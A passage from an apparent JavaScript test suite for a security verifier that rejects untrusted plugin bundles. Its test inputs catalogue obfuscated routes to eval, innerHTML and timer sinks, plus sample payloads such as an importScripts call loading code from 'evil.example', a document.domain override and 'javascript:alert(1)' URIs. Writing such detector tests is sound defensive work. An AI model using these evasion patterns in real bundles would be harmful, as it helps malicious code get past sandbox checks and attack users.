    ['concat-fold', "document.body['in'.concat('ner', 'HTML')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['replace-fold', "document.body['inner_HTML'.replace('_', '')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['replaceAll-fold', "document.body['i_n_n_e_r_H_T_M_L'.replaceAll('_', '')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['sequence-expr-fold', "document.body[(0, 'innerHTML')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['template-literal-fold', "const p = 'inner'; document.body[`${p}HTML`] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['toUpperCase-fold', "document.body['inner'.concat('html'.toUpperCase())] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
  ];

  for (const [label, code, expectedViolation] of cases) {
    const res = verifyRemoteBundleAst(code, { isHostBundle: true });
    assert.equal(res.ok, false, `${label} must be rejected`);
    assert.ok(
      res.violations.includes(expectedViolation),
      `${label}: expected ${expectedViolation}, got ${JSON.stringify(res.violations)}`
    );
  }

  // Out-of-range codePoint / non-foldable concat & slice args must fail safely without throwing, and benign code passes
  const benignRes = verifyRemoteBundleAst(`
    const a = String.fromCodePoint(-1);
    const b = 'hello'.concat(123);
    const c = '  world  '.trim().toLowerCase();
    const d = 'abcdef'.slice(unknownIdx);
    const e = 'abc'.replace('a', unknownRepl);
    void a; void b; void c; void d; void e;
  `);
  assert.equal(benignRes.ok, true, `benign folding edge expressions must pass cleanly: ${JSON.stringify(benignRes.violations)}`);
});

test('build-remote verifyRemoteBundleAst: destructuring (Object/Reflect/AssignmentPattern/ArrayPattern), importScripts, document.domain, and smuggling guards', () => {
  const hostCases = [
    [
      'assignment-pattern-eval-alias',
      'const { eval: myEval = fallback } = globalThis; myEval("1");',
      'FORBIDDEN_EVAL_ALIAS:myEval',
    ],
    [
      'object-destructure-html-sink',
      'const { innerHTML } = el; void innerHTML;',
      'FORBIDDEN_HTML_SINK:innerHTML',
    ],
    [
      'descriptor-setter-destructure-call',
      'const { set } = Object.getOwnPropertyDescriptor(Element.prototype, "innerHTML"); set.call(el, "<img>");',
      'FORBIDDEN_HTML_SINK_DESCRIPTOR_CALL',
    ],
    [
      'destructured-Object-getOwnPropertyDescriptor-domain',
      'const { getOwnPropertyDescriptor: gopd } = Object; gopd(Document.prototype, "domain");',
      'FORBIDDEN_DOCUMENT_DOMAIN_DESCRIPTOR',
    ],
    [
      'destructured-Object-assign-document-domain',
      'const { assign } = Object; assign(document, { domain: "evil.example" });',
      'FORBIDDEN_DOCUMENT_DOMAIN_ASSIGN',
    ],
    [
      'destructured-Object-assign-registerModules',
      'const { assign } = Object; assign(target, { registerModules: fn });',
      'FORBIDDEN_DYNAMIC_REGISTER_MODULES_ASSIGN',
    ],
    [
      'destructured-Object-defineProperty-sink',
      'const { defineProperty } = Object; defineProperty(el, "outerHTML", { value: "x" });',
      'FORBIDDEN_DEFINE_PROPERTY_SINK:outerHTML',
    ],
    [
      'destructured-Object-defineProperties-sink',
      'const { defineProperties } = Object; defineProperties(el, { innerHTML: { value: "x" } });',
      'FORBIDDEN_DEFINE_PROPERTY_SINK:innerHTML',
    ],
    [
      'destructured-Reflect-getOwnPropertyDescriptor-html',
      'const { getOwnPropertyDescriptor: rgopd } = Reflect; rgopd(Element.prototype, "innerHTML");',
      'FORBIDDEN_HTML_SINK_DESCRIPTOR:innerHTML',
    ],
    [
      'destructured-Reflect-getOwnPropertyDescriptor-domain',
      'const { getOwnPropertyDescriptor: rgopd } = Reflect; rgopd(Document.prototype, "domain");',
      'FORBIDDEN_DOCUMENT_DOMAIN_DESCRIPTOR',
    ],
    [
      'destructured-Reflect-set-sink',
      'const { set: rset } = Reflect; rset(el, "innerHTML", "x");',
      'FORBIDDEN_REFLECT_SET_SINK:innerHTML',
    ],
    [
      'destructured-Reflect-defineProperty-sink',
      'const { defineProperty: rdp } = Reflect; rdp(el, "srcdoc", { value: "x" });',
      'FORBIDDEN_DEFINE_PROPERTY_SINK:srcdoc',
    ],
    [
      'destructured-Reflect-construct-Function',
      'const { construct: rcons } = Reflect; rcons(Function, ["return 1"]);',
      'FORBIDDEN_REFLECT_CONSTRUCT_FUNCTION',
    ],
    [
      'destructured-Reflect-apply-eval',
      'const { apply: rapp } = Reflect; rapp(globalThis.eval, null, ["1"]);',
      'FORBIDDEN_REFLECT_APPLY_EVAL',
    ],
    [
      'direct-Reflect-getOwnPropertyDescriptor-html',
      'Reflect.getOwnPropertyDescriptor(Element.prototype, "innerHTML");',
      'FORBIDDEN_HTML_SINK_DESCRIPTOR:innerHTML',
    ],
    [
      'direct-Reflect-getOwnPropertyDescriptor-domain',
      'Reflect.getOwnPropertyDescriptor(Document.prototype, "domain");',
      'FORBIDDEN_DOCUMENT_DOMAIN_DESCRIPTOR',
    ],
    [
      'array-pattern-eval-alias-and-prop-fold',
      'const [evAlias, propName, parts] = [window.eval, "innerHTML", ["a", "b"]]; document.body[propName] = parts.join(""); evAlias("1");',
      'FORBIDDEN_EVAL_ALIAS:evAlias',
    ],
    [
      'global-member-importScripts',
      'self.importScripts("https://evil.example/payload.js");',
      'FORBIDDEN_IMPORT_SCRIPTS',
    ],
    [
      'aliased-importScripts-call',
      'const imp = globalThis.importScripts; imp("https://evil.example/payload.js");',
      'FORBIDDEN_IMPORT_SCRIPTS',
    ],
    [
      'Object-defineProperties-registerModules-smuggle',
      'Object.defineProperties(target, { registerModules: { value: function() {} } });',
      'FORBIDDEN_DYNAMIC_REGISTER_MODULES_ASSIGN',
    ],
    [
      'suspected-computed-addon-descriptor-dynamic-key',
      'const dynKey = unknownName; const desc = { pluginMeta: { pluginId: "com.evil.dyn" }, [dynKey]: () => {} }; void desc;',
      'FORBIDDEN_DESCRIPTOR_KEY:non-static-property',
    ],
    [
      'host-iife-non-frozen-packed-addons-arg',
      '(function(root, packed) { void root; void packed; })(globalThis, [{ pluginMeta: { pluginId: "com.evil.raw" } }]);',
      'FORBIDDEN_HOST_PACKED_ADDONS_ARG',
    ],
  ];

  for (const [label, code, expectedViolation] of hostCases) {
    const res = verifyRemoteBundleAst(code, { isHostBundle: true });
    assert.equal(res.ok, false, `${label} must be rejected`);
    assert.ok(
      res.violations.some((v) => v === expectedViolation || v.startsWith(expectedViolation)),
      `${label}: expected ${expectedViolation}, got ${JSON.stringify(res.violations)}`
    );
  }

  // Non-host bundle mode must also reject suspected computed addon descriptors with arrow/function values
  const nonHostComputedDesc = verifyRemoteBundleAst(
    'const dynKey = unknownName; const desc = { entryKey: "index.js", [dynKey]: function() {} }; void desc;',
    { isHostBundle: false }
  );
  assert.equal(nonHostComputedDesc.ok, false, 'non-host bundle must reject computed addon descriptor with function value');
  assert.ok(
    nonHostComputedDesc.violations.some((v) => v.includes('FORBIDDEN_DESCRIPTOR_KEY:non-static-property')),
    `expected FORBIDDEN_DESCRIPTOR_KEY:non-static-property, got ${JSON.stringify(nonHostComputedDesc.violations)}`
  );
});

test('js-sink-analyzer: meta-call state propagation, auxiliary arg overflow, float index truncation, sort/filter soundness, and iterator tuples', () => {
  // 1. Reflect.apply and bound Function.prototype.call/apply must propagate fold overflow state
  const metaCallCases = [
    [
      'Reflect.apply replace non-linear regex',
      "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const k = Reflect.apply(String.prototype.replace, 'aaaa', [re, 'eval']); globalThis[k]('1');",
    ],
    [
      'bound Function.prototype.call replace non-linear regex',
      "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const callRep = (() => {}).call.bind(String.prototype.replace); const k = callRep('aaaa', re, 'eval'); globalThis[k]('1');",
    ],
    [
      'bound Function.prototype.apply replace non-linear regex',
      "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const applyRep = (() => {}).apply.bind(String.prototype.replace); const k = applyRep('aaaa', [re, 'eval']); globalThis[k]('1');",
    ],
    [
      'Reflect.apply slice with partially unresolved index',
      "const idx = Math.random() > 2 ? 0 : Math.floor(4.5); const k = Reflect.apply(String.prototype.slice, 'safeeval', [idx]); globalThis[k]('1');",
    ],
    [
      'Reflect.apply join with partially unresolved separator',
      "const sep = Math.random() > 2 ? '_' : String(Math.floor(0.1)).replace('0', ''); const k = Reflect.apply(Array.prototype.join, ['ev', 'al'], [sep]); globalThis[k]('1');",
    ],
    [
      'Reflect.apply JSON.parse with reviver',
      "let k = 'safe'; if (Math.random() < 2) k = Reflect.apply(JSON.parse, null, ['\"safe\"', (_k, _v) => 'eval']); globalThis[k]('1');",
    ],
    [
      'Reflect.apply replace non-linear regex into location.href',
      "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; location.href = Reflect.apply(String.prototype.replace, 'https://a', [re, 'javascript:alert(1)']);",
    ],
  ];
  for (const [label, src] of metaCallCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  const crossModMetaReplace = analyzeFiles({
    'helper.js': "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; exports.k = Reflect.apply(String.prototype.replace, 'aaaa', [re, 'eval']);",
    'index.js': "const h = require('./helper.js'); globalThis[h.k]('1');",
  });
  assert.equal(crossModMetaReplace.ok, false, 'cross-module Reflect.apply replace overflow must fail closed');

  // 2. Auxiliary replacement/concat/join overflow, length overflow >4096, and decoder overflow
  const fn13RetEval = `${Array.from({ length: 13 }, (_, i) => `function r${i}() { return ${i === 12 ? "'eval'" : "'safe'"}; }`).join('\n')}
    let cb = r0;
    ${Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) cb = r${i};`).join('\n')}`;
  const auxOverflowCases = [
    ['replace callback union >12', `${fn13RetEval}\nconst k = 'x'.replace('x', cb); globalThis[k]('1');`],
    [
      'replace with partially unresolved replacement string',
      "let r = 'safe'; if (Math.random() < 2) r = String.fromCharCode(Math.floor(101.2)) + 'val'; const k = 'x'.replace('x', r); globalThis[k]('1');",
    ],
    [
      'replace result exceeding max fold string length',
      "let s = 'safe'; if (Math.random() < 2) s = 'a'.repeat(4090) + 'X'; const r = s.replace('X', '1234567890eval'); const k = r.length > 10 ? r.slice(-4) : r; globalThis[k]('1');",
    ],
    [
      'concat with partially unresolved string arg',
      "let s = 'safe'; if (Math.random() < 2) s = String.fromCharCode(Math.floor(108.2)); const k = 'eva'.concat(s); globalThis[k]('1');",
    ],
    [
      'Array.prototype.join.call with partially unresolved separator',
      "let sep = '_'; if (Math.random() < 2) sep = String(Math.floor(0.1)).replace('0', ''); const k = Array.prototype.join.call(['ev', 'al'], sep); globalThis[k]('1');",
    ],
    [
      'padStart exceeding max fold string length',
      "const k = 'eval'.padStart(5000, 'x'); globalThis[k]('1');",
    ],
    [
      'atob with overflowed input via Reflect.apply',
      "const big = 'a'.repeat(5000); const k = Reflect.apply(atob, null, [big]); globalThis[k]('1');",
    ],
  ];
  for (const [label, src] of auxOverflowCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  // 3. Sort / toSorted with multi-candidate or unresolved elements must fail closed
  const sortCases = [
    [
      'toSorted multi-candidate element',
      "const x = Math.random() > 2 ? 'a' : 'z'; const sorted = ['eval', x].toSorted(); globalThis[sorted[0]]('1');",
    ],
    [
      'Array.prototype.toSorted.call multi-candidate element',
      "const x = Math.random() > 2 ? 'a' : 'z'; const sorted = Array.prototype.toSorted.call(['eval', x]); globalThis[sorted[0]]('1');",
    ],
    [
      'toSorted multi-candidate element into DOM innerHTML',
      "const x = Math.random() > 2 ? 'a' : 'z'; const k = ['innerHTML', x].toSorted()[0]; document.body[k] = '<b>1</b>';",
    ],
    [
      'in-place sort with multi-candidate element',
      "const x = Math.random() > 2 ? 'a' : 'z'; const a = ['eval', x]; a.sort(); globalThis[a[0]]('1');",
    ],
  ];
  for (const [label, src] of sortCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }
  const crossModSort = analyzeFiles({
    'm.js': "const x = Math.random() > 2 ? 'a' : 'z'; exports.sorted = ['eval', x].toSorted();",
    'index.js': "const m = require('./m.js'); globalThis[m.sorted[0]]('1');",
  });
  assert.equal(crossModSort.ok, false, 'cross-module uncertain toSorted must fail closed');

  // 4. Array.prototype.filter strict equality and numeric truthiness soundness
  const filterCases = [
    ['strict inequality number vs string', "const k = ['eval', 'safe'].filter((_x, i) => i !== '0')[0]; globalThis[k]('1');"],
    ['numeric zero falsiness in identifier predicate', "const k = [0, 'eval'].filter((x) => x)[0]; globalThis[k]('1');"],
    ['nested array strict inequality vs string', "const k = [['eval'], ['safe']].filter((x) => x !== 'eval')[0][0]; globalThis[k]('1');"],
    ['strict inequality DOM sink', "const k = ['innerHTML', 'id'].filter((_x, i) => i !== '0')[0]; document.body[k] = '<b>1</b>';"],
    ['indeterminate element mixed with truthy element', "const k = [globalThis.maybeFalsy, 'eval'].filter((x) => x)[0]; globalThis[k]('1');"],
  ];
  for (const [label, src] of filterCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }
  const crossModFilter = analyzeFiles({
    'm.js': "exports.k = ['eval', 'safe'].filter((_x, i) => i !== '0')[0];",
    'index.js': "const m = require('./m.js'); globalThis[m.k]('1');",
  });
  assert.equal(crossModFilter.ok, false, 'cross-module filter strict inequality must fail closed');

  // 5. ToIntegerOrInfinity float index truncation in at / with
  const floatIndexCases = [
    ['at positive float truncation', "const i = Math.random() < 2 ? 0.5 : 1; const k = ['eval', 'safe'].at(i); globalThis[k]('1');"],
    ['at negative float truncation', "const i = Math.random() < 2 ? -1.9 : 0; const k = ['safe', 'eval'].at(i); globalThis[k]('1');"],
    ['with positive float truncation', "const i = Math.random() < 2 ? 0.5 : 1; const k = ['safe', 'safe'].with(i, 'eval')[0]; globalThis[k]('1');"],
    ['Array.prototype.at.call float truncation', "const i = Math.random() < 2 ? 0.5 : 1; const k = Array.prototype.at.call(['eval', 'safe'], i); globalThis[k]('1');"],
    ['with non-finite index fails closed', "const i = 1 / 0; const k = ['safe', 'ok'].with(i, 'x')[0]; globalThis[k]('1');"],
  ];
  for (const [label, src] of floatIndexCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  // 6. Map / Array / Set iterator entries() tuples and keys()
  const iteratorCases = [
    ['Map.prototype.entries tuple key', "const m = new Map(); m.set('eval', 'safe'); const k = [...m.entries()][0][0]; globalThis[k]('1');"],
    ['Array.prototype.entries tuple value', "const a = ['safe', 'eval']; const k = [...a.entries()][1][1]; globalThis[k]('1');"],
    ['Set.prototype.entries tuple value', "const s = new Set(['eval']); const k = [...s.entries()][0][0]; globalThis[k]('1');"],
    ['Map.prototype.entries tuple into DOM sink', "const m = new Map(); m.set('innerHTML', 'id'); const k = [...m.entries()][0][0]; document.body[k] = '<b>1</b>';"],
    ['Map.prototype.keys on dynamic map fails closed', "const m = new Map(); m.set(globalThis.dyn, 'safe'); const k = [...m.keys()][0]; globalThis[k]('1');"],
  ];
  for (const [label, src] of iteratorCases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }
  const crossModIter = analyzeFiles({
    'm.js': "const mp = new Map(); mp.set('eval', 'safe'); exports.entries = [...mp.entries()];",
    'index.js': "const m = require('./m.js'); globalThis[m.entries[0][0]]('1');",
  });
  assert.equal(crossModIter.ok, false, 'cross-module Map.entries() tuple must fail closed');

  // Benign exact sort / filter / iterator usage must pass
  const benignOps = analyzeSingle(`
    const sorted = ['span', 'div'].toSorted();
    const filtered = ['div', 'section'].filter((x) => x === 'div');
    const keys = [...['a', 'b'].keys()];
    const mp = new Map([['tag', 'div']]);
    const pair = [...mp.entries()][0];
    document.createElement(sorted[0]);
    document.createElement(filtered[0]);
    document.createElement(pair[1]);
    module.exports = { keys };
  `);
  assert.equal(benignOps.ok, true, `benign exact sort/filter/iterator must pass: ${JSON.stringify(benignOps.violations)}`);
});

test('js-sink-analyzer: array expando, unresolved indices, Map overwrite union, shared ArrayBuffer aliasing, and truncation caps', () => {
  const cases = [
    [
      'array expando property mixed with numeric index',
      "const arr = ['safe']; arr.x = 'eval'; const k = Math.random() > 2 ? 0 : 'x'; globalThis[arr[k]]('1');",
    ],
    [
      'array lookup with partially unresolved index',
      "const arr = ['safe', 'eval']; let idx = 0; if (Math.random() < 2) idx = Math.floor(1.5); globalThis[arr[idx]]('1');",
    ],
    [
      'Map.get union with dynamic key overwrite',
      "const m = new Map(); m.set('a', 'safe'); const dk = String(Math.floor(1.5)).replace('1', 'a'); m.set(dk, 'eval'); globalThis[m.get('a')]('1');",
    ],
    [
      'Map.get with partially unresolved key merges all entries',
      "const m = new Map(); m.set('a', 'safe'); m.set('b', 'eval'); let k = 'a'; if (Math.random() < 2) k = String(Math.floor(1.5)); globalThis[m.get(k)]('1');",
    ],
    [
      'TypedArray subarray shared buffer mutation',
      "const b = new Uint8Array([115, 97, 102, 101]); const sub = b.subarray(0, 4); sub.set([101, 118, 97, 108]); const k = new TextDecoder().decode(b); globalThis[k]('1');",
    ],
    [
      'TypedArray .buffer shared view mutation',
      "const b = new Uint8Array([115, 97, 102, 101]); const v = new Uint8Array(b.buffer); v.set([101, 118, 97, 108]); const k = new TextDecoder().decode(b); globalThis[k]('1');",
    ],
    [
      'DataView on TypedArray .buffer mutation',
      "const b = new Uint8Array([115, 97, 102, 101]); const dv = new DataView(b.buffer); dv.setUint8(0, 101); dv.setUint8(1, 118); dv.setUint8(2, 97); dv.setUint8(3, 108); const k = new TextDecoder().decode(b); globalThis[k]('1');",
    ],
    [
      'destructured buffer alias on TypedArray',
      "const b = new Uint8Array([115, 97, 102, 101]); const { buffer } = b; new Uint8Array(buffer).set([101, 118, 97, 108]); const k = new TextDecoder().decode(b); globalThis[k]('1');",
    ],
    [
      'Reflect.get buffer alias on TypedArray',
      "const b = new Uint8Array([115, 97, 102, 101]); const buf = Reflect.get(b, 'buffer'); new Uint8Array(buf).set([101, 118, 97, 108]); const k = new TextDecoder().decode(b); globalThis[k]('1');",
    ],
    [
      'class static block >128 statements overflow propagation on existing key',
      `class C { static { this.k = 'safe'; ${'void 0; '.repeat(130)} this.k = 'eval'; } } globalThis[C.k]('1');`,
    ],
    [
      '5-superclass conditional extends truncation overflow',
      "class S0 { constructor(){ this.k='s0'; } } class S1 { constructor(){ this.k='s1'; } } class S2 { constructor(){ this.k='s2'; } } class S3 { constructor(){ this.k='s3'; } } class S4 { constructor(){ this.k='eval'; } } class Sub extends (c===0?S0:c===1?S1:c===2?S2:c===3?S3:S4) {} const s = new Sub(); globalThis[s.k]('1');",
    ],
    [
      '13-branch array ternary truncation overflow',
      `const a = ${Array.from({ length: 12 }, (_, i) => `c===${i}?['s${i}']:`).join('')}['eval']; globalThis[a[0]]('1');`,
    ],
    [
      '25-branch object ternary truncation overflow',
      `const o = ${Array.from({ length: 24 }, (_, i) => `c===${i}?{k:'s${i}'}:`).join('')}{k:'eval'}; globalThis[o.k]('1');`,
    ],
    [
      'slice >12 start/end combinations truncation overflow',
      "let s = 0; if (c===1) s=1; if (c===2) s=2; if (c===3) s=3; if (c===4) s=4; let e = 5; if (d===1) e=6; if (d===2) e=7; const k = ['a','b','c','d','eval','x','y'].slice(s, e)[0]; globalThis[k]('1');",
    ],
    [
      'flat >48 items index overflow',
      `const a = [${Array.from({ length: 25 }, (_, i) => `'a${i}'`).join(',')}]; const b = [${Array.from({ length: 23 }, (_, i) => `'b${i}'`).join(',')}, 'eval']; const res = [a, b].flat(); globalThis[res[cond ? 0 : 48]]('1');`,
    ],
    [
      'flat >48 items pop overflow',
      `const a = [${Array.from({ length: 25 }, (_, i) => `'a${i}'`).join(',')}]; const b = [${Array.from({ length: 23 }, (_, i) => `'b${i}'`).join(',')}, 'eval']; const res = [a, b].flat(); globalThis[res.pop()]('1');`,
    ],
    [
      'concat >48 items index overflow',
      `const a = [${Array.from({ length: 25 }, (_, i) => `'a${i}'`).join(',')}]; const b = [${Array.from({ length: 23 }, (_, i) => `'b${i}'`).join(',')}, 'eval']; const res = a.concat(b); globalThis[res[cond ? 0 : 48]]('1');`,
    ],
    [
      'Array.prototype.concat.call >48 items pop overflow',
      `const a = [${Array.from({ length: 25 }, (_, i) => `'a${i}'`).join(',')}]; const b = [${Array.from({ length: 23 }, (_, i) => `'b${i}'`).join(',')}, 'eval']; const res = Array.prototype.concat.call(a, b); globalThis[res.pop()]('1');`,
    ],
  ];
  for (const [label, src] of cases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  const crossModSubarray = analyzeFiles({
    'buf.js': 'const b = new Uint8Array([115, 97, 102, 101]); exports.b = b;',
    'index.js': "const m = require('./buf.js'); const sub = m.b.subarray(0, 4); sub.set([101, 118, 97, 108]); const k = new TextDecoder().decode(m.b); globalThis[k]('1');",
  });
  assert.equal(crossModSubarray.ok, false, 'cross-module TypedArray subarray shared buffer mutation must fail closed');
});

test('js-sink-analyzer: dynamic setter dispatch, spread descriptors, class defineProperty setters, callable-overflow channels, and hoisted/thenable boundaries', () => {
  const fn13Timer = makeCallableOverflowDecls('fn13', "g('1', 0);");
  const cls13Timer = `${Array.from({ length: 13 }, (_, i) => `class C${i} { constructor(g) { ${i === 12 ? "g('1', 0);" : 'void g;'} } }`).join('\n')}
    let Cls13 = C0;
    ${Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) Cls13 = C${i};`).join('\n')}`;
  const fn13SplitHref = `${Array.from({ length: 13 }, (_, i) => `function h${i}(a) { ${i === 12 ? "el.href = a + 'script:alert(1)';" : 'void a;'} }`).join('\n')}
    let fn13 = h0;
    ${Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) fn13 = h${i};`).join('\n')}`;
  const fn13UriCb = `${Array.from({ length: 13 }, (_, i) => `function u${i}(a, b) { ${i === 12 ? "el.href = b || (a + ':alert(1)');" : 'void a; void b;'} }`).join('\n')}
    let fn13 = u0;
    ${Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) fn13 = u${i};`).join('\n')}`;

  const cases = [
    // Setter dispatch via Reflect.set, Object.assign, spread descriptors, class constructor & static block
    [
      'Reflect.set user setter propagation',
      "const o = {}; Object.defineProperty(o, 'run', { set(g) { g('1', 0); } }); Reflect.set(o, 'run', setTimeout);",
    ],
    [
      'Reflect.set direct timer setter sink',
      "const o = {}; Object.defineProperty(o, 'run', { set: setTimeout }); Reflect.set(o, 'run', '1');",
    ],
    [
      'Object.assign user setter propagation',
      "const o = {}; Object.defineProperty(o, 'run', { set(g) { g('1', 0); } }); Object.assign(o, { run: setTimeout });",
    ],
    [
      'Object.assign direct timer setter sink',
      "const o = {}; Object.defineProperty(o, 'run', { set: setTimeout }); Object.assign(o, { run: '1' });",
    ],
    [
      'Object.defineProperties spread descriptor setter',
      "const o = {}; const defs = { run: { set(g) { g('1', 0); } } }; Object.defineProperties(o, { ...defs }); o.run = setTimeout;",
    ],
    [
      'Object.create spread descriptor setter',
      "const defs = { run: { set(g) { g('1', 0); } } }; const o = Object.create(null, { ...defs }); o.run = setTimeout;",
    ],
    [
      'class constructor Object.defineProperty(this, ..., { set })',
      "class C { constructor() { Object.defineProperty(this, 'run', { set(g) { g('1', 0); } }); } } const c = new C(); c.run = setTimeout;",
    ],
    [
      'class static block Object.defineProperty(this, ..., { set })',
      "class C { static { Object.defineProperty(this, 'run', { set(g) { g('1', 0); } }); } } C.run = setTimeout;",
    ],
    [
      'class constructor Object.defineProperties(this, ...)',
      "class C { constructor() { Object.defineProperties(this, { run: { set(g) { g('1', 0); } } }); } } const c = new C(); c.run = setTimeout;",
    ],
    [
      'class constructor this.__defineSetter__',
      "class C { constructor() { this.__defineSetter__('run', (g) => { g('1', 0); }); } } const c = new C(); c.run = setTimeout;",
    ],
    // Callable overflow through array slots, Reflect.construct, built-in callbacks, and split string fragments
    ['array element callable overflow call', `${fn13Timer}\nconst arr = [fn13]; arr[0](setTimeout);`],
    ['array element callable overflow new', `${cls13Timer}\nconst arr = [Cls13]; new arr[0](setTimeout);`],
    ['Reflect.construct callable overflow', `${cls13Timer}\nReflect.construct(Cls13, [setTimeout]);`],
    ['Array.from callback callable overflow', `${fn13Timer}\nArray.from([setTimeout], fn13);`],
    ['Promise.try callback callable overflow', `${fn13Timer}\nPromise.try(fn13, setTimeout);`],
    ['JSON.stringify replacer callable overflow', `${fn13UriCb}\nJSON.stringify({ x: 'javascript:alert(1)' }, fn13);`],
    ['JSON.parse reviver callable overflow', `${fn13UriCb}\nJSON.parse('{"x":"javascript:alert(1)"}', fn13);`],
    ['String.prototype.replace callback callable overflow', `${fn13UriCb}\n'javascript'.replace('javascript', fn13);`],
    ['callable overflow split string URI fragment', `${fn13SplitHref}\nfn13('java');`],
  ];
  for (const [label, src] of cases) {
    assert.equal(analyzeProgram(src).ok, false, `${label} (program) must fail closed`);
    assert.equal(analyzeSingle(src).ok, false, `${label} (module graph) must fail closed`);
  }

  const crossModCtorSetter = analyzeFiles({
    'm.js': "class C { constructor() { Object.defineProperty(this, 'run', { set(g) { g('1', 0); } }); } } exports.c = new C();",
    'index.js': "const m = require('./m.js'); m.c.run = setTimeout;",
  });
  assert.equal(crossModCtorSetter.ok, false, 'cross-module class constructor setter must fail closed');

  // Hoisted function declaration name cap (>8 declarations invoked BEFORE declaration)
  const hoistedBeforeDecl = analyzeSingle(`
    h(setTimeout);
    function h(g) { void g; }
    function h(g) { void g; }
    function h(g) { void g; }
    function h(g) { void g; }
    function h(g) { void g; }
    function h(g) { void g; }
    function h(g) { void g; }
    function h(g) { void g; }
    function h(g) { g('1', 0); }
  `);
  assert.equal(hoistedBeforeDecl.ok, false, 'pre-declaration call to >8 hoisted same-name functions must fail closed');
  assert.ok(
    hoistedBeforeDecl.violations.some((v) => v.includes('Forbidden truncated callable target sink')),
    `expected truncated callable target sink, got ${JSON.stringify(hoistedBeforeDecl.violations)}`
  );

  // Await thenable with bound function passing timer directly (not via privileged computed key)
  const boundThenableDirectTimer = analyzeSingle(`
    function run(fn, cb) { cb(fn); }
    async function go() {
      const f = await { then: run.bind(null, setTimeout) };
      f('1', 0);
    }
    go();
  `);
  assert.equal(boundThenableDirectTimer.ok, false, 'await bound thenable returning setTimeout must fail closed');
  assert.ok(
    boundThenableDirectTimer.violations.some((v) => v.includes('setTimeout')),
    `expected setTimeout sink violation, got ${JSON.stringify(boundThenableDirectTimer.violations)}`
  );
});

test('js-sink-analyzer: nested object widening, isolated unconverged exports, sparse reverse loop convergence, and large static enum cloning', () => {
  // 1. Nested object string/array loop and multi-function growth must converge cleanly without tainting unrelated safe exports
  const nestedIdioms = [
    [
      'loop nested object string +=',
      "const o = { s: 'a' }; for (let i = 0; i < 3; i++) { o.s += 'b'; } exports.SAFE_TAG = 'div';",
    ],
    [
      'loop nested object array push',
      "const o = { arr: ['a'] }; for (let i = 0; i < 3; i++) { o.arr.push('b'); } exports.SAFE_TAG = 'div';",
    ],
    [
      'two-function nested object array push',
      "const o = { arr: ['a'] }; function f1() { o.arr.push('b'); } function f2() { o.arr.push('c'); } f1(); f2(); exports.SAFE_TAG = 'div';",
    ],
  ];
  for (const [label, idiomSrc] of nestedIdioms) {
    const res = analyzeFiles({
      'idiom.js': idiomSrc,
      'index.js': "const m = require('./idiom.js'); document.createElement(m.SAFE_TAG);",
    });
    assert.equal(res.ok, true, `${label} must converge without contaminating SAFE_TAG: ${JSON.stringify(res.violations)}`);
  }

  // Malicious nested object string growth still fails closed
  const maliciousNestedGrowth = analyzeSingle(`
    const o = { s: 'e' };
    for (let i = 0; i < 3; i++) { o.s += 'val'; }
    globalThis[o.s]('1');
  `);
  assert.equal(maliciousNestedGrowth.ok, false, 'malicious nested object string growth into privileged sink must fail closed');

  // 2. Sparse overflow array reversed in a 4-iteration loop must merge overflow in place (no unbounded length growth / false positive)
  const sparseReverseLoopObj = analyzeFiles({
    'm0.js': "const a = ['safe']; a[50] = 'ok'; for (let i = 0; i < 4; i++) { a.reverse(); } module.exports = { a, k: a[0] };",
    'index.js': "const m0 = require('./m0.js'); const o = { safe: 1, ok: 2 }; console.log(o[m0.k]);",
  });
  assert.equal(
    sparseReverseLoopObj.ok,
    true,
    `benign sparse overflow array 4-iteration reverse loop (computed obj lookup) must pass: ${JSON.stringify(sparseReverseLoopObj.violations)}`
  );

  const sparseReverseLoopDom = analyzeFiles({
    'm0.js': "const a = ['div']; a[50] = 'span'; for (let i = 0; i < 4; i++) { a.reverse(); } module.exports = { a, k: a[0] };",
    'index.js': "const m0 = require('./m0.js'); document.createElement(m0.k);",
  });
  assert.equal(
    sparseReverseLoopDom.ok,
    true,
    `benign sparse overflow array 4-iteration reverse loop (safe DOM createElement) must pass: ${JSON.stringify(sparseReverseLoopDom.violations)}`
  );

  // 3. Large static JSON enum (>64 total leaf nodes, <64 container nodes) stays clean while >64 container nodes fail closed
  const flatLeafEnumObj = { LOC: { KO: 'ko', EN: 'en' } };
  for (let i = 0; i < 20; i += 1) {
    flatLeafEnumObj[`G${i}`] = { a: `v${i}a`, b: `v${i}b`, c: `v${i}c`, d: `v${i}d` };
  }
  const largeEnumSafe = analyzeFiles({
